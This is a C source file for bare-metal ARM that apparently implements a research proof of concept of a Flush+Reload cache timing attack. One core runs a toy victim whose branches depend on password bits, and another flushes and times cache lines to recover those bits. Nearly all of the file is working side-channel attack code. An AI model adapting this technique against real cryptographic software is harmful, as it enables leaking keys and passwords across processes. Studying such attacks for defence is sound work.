#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <arm_acle.h>
#define ONLY_THREAD_SAFE_PRINTF 1
#include "basic_kernel.h"
#include <limits.h>

event_t victim_event = INIT_EVENT;
event_t attack_event = INIT_EVENT;
//#define SYNC_ATTACK 1
#ifndef SYNC_ATTACK 
#define SYNC_ATTACK 0
#endif

#define NO_NOISY_CPU
void *zero_path_addr;
void *common_path_addr;
#define N_PASSW 32
#ifndef COMPRESS_PASSW
	#define COMPRESS_PASSW 0xff00f0ca
#endif // !COMPRESS_PASS



#define NOP_PADDER4(i,PRE_TEXT,POST_TEXT) \
	switch (i)\
	{\
		default:\
		case 0:\
			{PRE_TEXT;}\
			;\
			{POST_TEXT; }\
			break;\
		case 1:\
			{PRE_TEXT;}\
			__asm volatile("nop\n nop"); \
			{POST_TEXT; }\
			break;\
		case 2:\
			{PRE_TEXT;}\
			__asm volatile("nop \n nop \n nop \n nop");\
			{POST_TEXT; }\
			break;\
		case 3:\
			{PRE_TEXT;}\
			__asm volatile("nop \n nop \n nop \n nop \n nop \n nop");\
			{POST_TEXT; }\
				break; \
	}\



int test_output;
void read_test(void * params) {
	
	int* addr = (int*)params;
	test_output = *addr;
}
void read_test(void * params);
void fl_rl_attack_async();
void fl_rl_attack_sync();
void fl_rl_victim_async(uint64_t cw_passw);
void fl_rl_victim_sync(uint64_t cw_passw);
void noisy_cpu();
void victim_crypto_function(int *password, int *message, int *destination);


void decompress_password(uint64_t p, int * dest){ 
	for (int i = 0; i < N_PASSW;i++) {

		dest[i] = ((p >> i) & 1);
	}
}


int main(int argc,char* argv[]) {
	uint64_t cw_passw=COMPRESS_PASSW;

	if(get_cpuid() == 0){
		for(int i=0;i<argc;i++){
			if(strcmp(argv[i],"-date")==0){
				printf("date=%s\n",argv[i+1]);
			}

			if(strcmp(argv[i],"-password")==0){
				cw_passw=strtol(argv[i+1],NULL,0);
				printf("password=%s=%lx\n",argv[i+1],cw_passw);

			}
		}
		#if SYNC_ATTACK
			fl_rl_victim_sync(cw_passw);
		#else
			fl_rl_victim_async(cw_passw);
		#endif 
	}else if (get_cpuid() == 1) {
		#if SYNC_ATTACK
			fl_rl_attack_sync();
		#else
			fl_rl_attack_async();
		#endif
		exit(0);
	} else {
		
		noisy_cpu();
	}
		exit(0);
}


void fl_rl_victim_sync(uint64_t cw_passw) {
	printf("synchronous victim\n");
	int password[N_PASSW];
	decompress_password(cw_passw,password);
	set_event(&attack_event);
	wait_for_event(&victim_event,1);
	//meeting point

	while (1) {
		wait_for_event(&victim_event, 1);
		printf("starting password operation \n");
		set_event(&attack_event);

		for (int i = 0; i < N_PASSW; i++) {
			wait_for_event(&victim_event, 1);//flushed
				ONE_CACHE_LINE_OF_NOP;
			if (password[i]) {
				ONE_CACHE_LINE_OF_NOP;
			}
			else {
				ONE_CACHE_LINE_OF_NOP;
				ONE_CACHE_LINE_OF_NOP;
				ONE_CACHE_LINE_OF_NOP;
				ONE_CACHE_LINE_OF_NOP_sym(sync_zero_path);
				ONE_CACHE_LINE_OF_NOP;
				ONE_CACHE_LINE_OF_NOP;
				ONE_CACHE_LINE_OF_NOP;
			}
			printf("victim:it%i\n",i);
			set_event(&attack_event);//synchro
		}

		wait_for_event(&victim_event, 1);
	}
	return;

}
void fl_rl_attack_sync() 
{
	printf("synchronous attack\n");
	zero_path_addr = LD_SYM(sync_zero_path);
	set_event(&victim_event);
	wait_for_event(&attack_event,1);//meeting point
	//__asm volatile("MSR CSSELR_EL1,%0"::"r"(0x2));

	set_event(&victim_event);
	wait_for_event(&attack_event, 1);
	set_event(&victim_event);
	uint64_t dura_tab[N_PASSW];
	for (int i = 0; i < N_PASSW; i++) {//empty pass for password preparation (allow to have the code in ram)

		wait_for_event(&attack_event, 1); //branch step is finish
		dura_tab[i] = cache_timing(zero_path_addr);
		printf("attack:it%i\n",i);
		set_event(&victim_event);//synchro
		
	}

	//finished
        method_to_delimit_data_output();
	for (int i = 1; i < N_PASSW; i++) {
		printf("[%i]=%li\n", i, dura_tab[i]);
	}
}

#define N_MEASURE 3 //3*4 //how many measure pert point (not less than 3 measure because they are 3 traces)
#define SIZE_N 500 //length of traces (how many point inside a traces)
#define NO_NOP_PADDED_MEASURE
mutex_t uart_mutex=INIT_MUTEX;
#define TIMING_FOR_NOTICING_ENTRY 110//lower filters more
#define SLOW_DOWN_TIME 25
//#define DEBUG_ASYNC_ATTACK
void fl_rl_attack_async() 
{
	printf("asynchronous attack\n");
	uint64_t one_tab[SIZE_N];
	uint64_t zero_tab[SIZE_N];
	uint64_t common_tab[SIZE_N];
    memset(zero_tab, 0, sizeof(uint64_t) * SIZE_N);
	memset(one_tab, 0, sizeof(uint64_t) * SIZE_N);
	memset(common_tab, 0, sizeof(uint64_t) * SIZE_N);
    int i = 0;
	void* one_path_addr = LD_SYM(one_path);
	void* zero_path_addr = LD_SYM(zero_path);
    void* common_path_addr = LD_SYM(common_path);

	//set_event(&victim_event);
	//wait_for_event(&attack_event,1);//meeting point
	__asm volatile("MSR CSSELR_EL1,%0"::"r"(0x2));
	fast_dcache_flush(zero_path_addr);
	fast_dcache_flush(one_path_addr);
	fast_dcache_flush(victim_crypto_function);
	//set_event(&victim_event);
	//wait_for_event(&attack_event, 1);//preparation is ready
	
	
	#ifdef DEBUG_ASYNC_ATTACK
	uint64_t t=cache_timing(victim_crypto_function);
	while (1) {//debugging attack
		t = cache_timing(victim_crypto_function);
		printf("timing function=%lli\n", t);
		if (t <=  TIMING_FOR_NOTICING_ENTRY) {
			printf("****************CAUGHT*******************\n",2);
		}
	}
	#endif
	uint64_t start = get_system_counter();
    
	for (int j = 0; j < N_MEASURE; j++) {
		printf("start new measure[%i/%i]!!\n",j,N_MEASURE);
		/*switch (j%3) {
					case 0:
                         prefetch(zero_tab, sizeof(uint64_t) * SIZE_N);
					break;
					case 1:
						prefetch(one_tab, sizeof(uint64_t) * SIZE_N);
					break;
					case 2:
						prefetch(common_tab, sizeof(uint64_t) * SIZE_N);
					break;
		}*/
		__asm volatile("DC IVAC, %0" ::"r"(zero_path_addr));
		__asm volatile("DC IVAC, %0" ::"r"(common_path_addr));
		__asm volatile("DC IVAC, %0" ::"r"(one_path_addr));
		
		
		
		 ;

		//fast_dcache_flush(zero_path_addr);
		#ifdef NO_NOP_PADDED_MEASURE
		int k = 0;
		#else
		 int k = (j / 3) % 4;
		 #endif
		 __asm volatile("DC IVAC, %0" ::"r"(victim_crypto_function));
       switch (j%3) {
         case 0://zero path
			 NOP_PADDER4(k,
				 while (cache_timing(victim_crypto_function) > TIMING_FOR_NOTICING_ENTRY);
			 ,
				 //zero_tab[i] += cache_timing(zero_path_addr);
				 for (i = 0; i < SIZE_N; i++) {

					 //__asm volatile("DC IVAC, %0" ::"r"(common_path_addr+64));
					 __asm volatile("DC IVAC, %0" ::"r"(common_path_addr));
					 //__asm volatile("DC IVAC, %0" ::"r"(one_path_addr));
					 zero_tab[i] += cache_timing(zero_path_addr);


					 //__asm volatile("DC IVAC, %0" ::"r"(common_path_addr+64));
				 });
         break;
         case 1://one_path
			 NOP_PADDER4(k,
				 while (cache_timing(victim_crypto_function) > TIMING_FOR_NOTICING_ENTRY);
			 ,
				 //one_tab[i] += cache_timing(one_path_addr);
				 for (i = 0; i < SIZE_N; i++) {

					 //__asm volatile("DC IVAC, %0" ::"r"(common_path_addr+64));
					 __asm volatile("DC IVAC, %0" ::"r"(common_path_addr));
					 //__asm volatile("DC IVAC, %0" ::"r"(zero_path_addr));
					 one_tab[i] += cache_timing(one_path_addr);


					 //__asm volatile("DC IVAC, %0" ::"r"(common_path_addr+64));
				 });

          break;
		
		  case 2://common path
			  NOP_PADDER4(k,
				  while (cache_timing(victim_crypto_function) > TIMING_FOR_NOTICING_ENTRY); 
				  ,
					  for (i = 0; i < SIZE_N; i++) {
						  //__asm volatile("DC IVAC, %0" ::"r"(one_path_addr));
						  //__asm volatile("DC IVAC, %0" ::"r"(zero_path_addr));
						  common_tab[i] += cache_timing(common_path_addr);
					  });
           break;
	
	      default:
                  break;
		}

		//fast_dcache_flush(victim_crypto_function);
	}
	//mutex_lock(&uart_mutex);
	method_to_delimit_data_output();
	//finished
	uint64_t end=get_system_counter();
	printf("[%li:%li]:finished attack\n",start,end);
	uint64_t iter_tot=(end-start)/SLOW_DOWN_TIME;
    printf("iteration_total=%li\n",iter_tot); 
	printf("total_call=%li\n",iter_tot/N_PASSW);
	for (i = 0; i < SIZE_N ; i++) {
		printf("z[%i]=%li,o[%i]=%li,", i, zero_tab[i],i,one_tab[i]);
		printf("C[%i]=%li",i,common_tab[i]);
		  
		printf( "\n");
	}

}





void fl_rl_victim_async(uint64_t cw_passw) {
printf("asynchronous victim\n");
  int password[N_PASSW];
  int message[N_PASSW];
  int destination[N_PASSW];
  decompress_password(cw_passw, password);
  printf("password=%li\n",(uint64_t)COMPRESS_PASSW);
	;
	for (int i = 0; i < N_PASSW; i++) {
			printf("password[%i]=%i\n", i, password[i]);
	}
	printf("starting password operation(s) \n");
	uint64_t start = get_system_counter();
	while (1) {
		sleep_syscounter(1000);
		//mutex_lock(&uart_mutex);
		//printf("starting password preparation \n");
		
		
		//printf("ready to  operate on the pasword \n");
		
        victim_crypto_function(password, message, destination);


		//mutex_unlock(&uart_mutex);
		sleep_syscounter(60000);

	}
	printf("[%li:%li]:finished victim\n",start,get_system_counter());
	//return;

}
#define NOISY_BUFF 2*1024*1024LL
void noisy_cpu(){
	//srand(get_cpuid());
	
	#ifndef NO_NOISY_CPU
	char noisy_buffer[NOISY_BUFF];
	printf("I'm a noisy CPU\n");
	while (1) {
		noisy_buffer[(rand() * NOISY_BUFF) / INT_MAX] = rand() % 255;
	}
	#endif
	__asm("wfi\n wfi");

}
void victim_crypto_function(int * password , int* message,int* destination) {
		for (int i = 0; i < 100; i++){
			ONE_CACHE_LINE_OF_NOP;
		}
		ONE_CACHE_LINE_OF_NOP;
		for (int i = 0; i < N_PASSW; i++) {
			//printf("password[%i]=%i\n", i, password[i]);
			ONE_CACHE_LINE_OF_NOP;
			ONE_CACHE_LINE_OF_NOP_sym(common_path);
			ONE_CACHE_LINE_OF_NOP;
			sleep_syscounter(SLOW_DOWN_TIME);
			if (password[i]) {
				ONE_CACHE_LINE_OF_NOP;
				ONE_CACHE_LINE_OF_NOP_sym(one_path);
				ONE_CACHE_LINE_OF_NOP;
				sleep_syscounter(SLOW_DOWN_TIME);
				ONE_CACHE_LINE_OF_NOP;
			}
			else 
			{
				ONE_CACHE_LINE_OF_NOP;
				ONE_CACHE_LINE_OF_NOP_sym(zero_path);
				ONE_CACHE_LINE_OF_NOP;
				sleep_syscounter(SLOW_DOWN_TIME);
				ONE_CACHE_LINE_OF_NOP;
			}


		}

}

/*
void victim_crypto_function_A(int* password, int* message, int* destination) {
	ONE_CACHE_LINE_OF_NOP;
	ONE_CACHE_LINE_OF_NOP;
	ONE_CACHE_LINE_OF_NOP;
	for (int i = 0; i < N_PASSW; i++) {
		//printf("password[%i]=%i\n", i, password[i]);
		ONE_CACHE_LINE_OF_NOP_sym(common_path);
		if (password[i]) {
			ONE_CACHE_LINE_OF_NOP_sym(one_path);
		}
		else {
			ONE_CACHE_LINE_OF_NOP_sym(zero_path);
		}
	}

}
*/